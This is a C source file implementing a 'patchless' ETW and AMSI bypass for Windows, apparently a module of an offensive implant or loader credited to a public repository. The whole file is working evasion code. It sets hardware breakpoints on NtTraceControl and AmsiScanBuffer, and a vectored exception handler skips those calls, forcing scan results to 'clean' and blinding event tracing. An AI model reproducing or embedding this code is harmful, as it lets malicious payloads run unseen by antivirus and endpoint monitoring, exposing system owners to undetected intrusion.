// evasion_etw_amsi.c — Patchless ETW/AMSI Bypass
// Source: https://github.com/TheEnergyStory/PatchlessEtwAndAmsiBypass
// License: BSD-3-Clause
#include "global.h"

#if defined(ENABLE_ETW_BYPASS) || defined(ENABLE_AMSI_BYPASS)

PVOID g_pNtTraceControl = NULL;
PVOID g_pAmsiScanBuffer = NULL;

static ULONG VehHandler(PEXCEPTION_POINTERS pExInfo) {
    if (pExInfo->ExceptionRecord->ExceptionCode != EXCEPTION_SINGLE_STEP)
        return EXCEPTION_CONTINUE_SEARCH;

    PVOID addr = pExInfo->ExceptionRecord->ExceptionAddress;
    PCONTEXT ctx = pExInfo->ContextRecord;

#ifdef ENABLE_ETW_BYPASS
    if (addr == g_pNtTraceControl) {
        DebugLog("[ETW] Intercepted NtTraceControl");
        ULONG_PTR ret = *(ULONG_PTR*)ctx->Rsp;
        ctx->Rip = ret;
        ctx->Rsp += 8;
        return EXCEPTION_CONTINUE_EXECUTION;
    }
#endif

#ifdef ENABLE_AMSI_BYPASS
    if (addr == g_pAmsiScanBuffer) {
        DebugLog("[AMSI] Intercepted AmsiScanBuffer");
        PULONG pResult = *(PULONG*)(ctx->Rsp + 48);
        *pResult = 0;
        ULONG_PTR ret = *(ULONG_PTR*)ctx->Rsp;
        ctx->Rip = ret;
        ctx->Rsp += 8;
        ctx->Rax = S_OK;
        return EXCEPTION_CONTINUE_EXECUTION;
    }
#endif

    return EXCEPTION_CONTINUE_SEARCH;
}

BOOL SetupPatchlessBypass(BOOL bEtw, BOOL bAmsi) {
    HMODULE hNtDll = GetModuleHandleA("ntdll.dll");
    if (!hNtDll) return FALSE;

    PVOID pHandler = AddVectoredExceptionHandler(1, (PVECTORED_EXCEPTION_HANDLER)VehHandler);
    if (!pHandler) { DebugLog("[-] VEH register failed"); return FALSE; }

    CONTEXT ctx = { .ContextFlags = CONTEXT_DEBUG_REGISTERS };
    if (!GetThreadContext(GetCurrentThread(), &ctx)) return FALSE;

    ctx.Dr0 = 0; ctx.Dr1 = 0; ctx.Dr7 = 0;

#ifdef ENABLE_ETW_BYPASS
    if (bEtw) {
        g_pNtTraceControl = GetProcAddress(hNtDll, "NtTraceControl");
        if (!g_pNtTraceControl) return FALSE;
        ctx.Dr0 = (ULONG_PTR)g_pNtTraceControl;
        ctx.Dr7 |= 0x1;
        DebugLog("[+] HW BP on NtTraceControl (Dr0)");
    }
#endif

#ifdef ENABLE_AMSI_BYPASS
    if (bAmsi) {
        HMODULE hAmsi = LoadLibraryA("amsi.dll");
        if (!hAmsi) return FALSE;
        g_pAmsiScanBuffer = GetProcAddress(hAmsi, "AmsiScanBuffer");
        if (!g_pAmsiScanBuffer) return FALSE;
        ctx.Dr1 = (ULONG_PTR)g_pAmsiScanBuffer;
        ctx.Dr7 |= 0x4;
        DebugLog("[+] HW BP on AmsiScanBuffer (Dr1)");
    }
#endif

    PFN_NtContinue pfnNtContinue = (PFN_NtContinue)GetProcAddress(hNtDll, "NtContinue");
    if (!pfnNtContinue) return FALSE;

    NTSTATUS status = pfnNtContinue(&ctx, FALSE);
    return (status == 0);
}

#endif
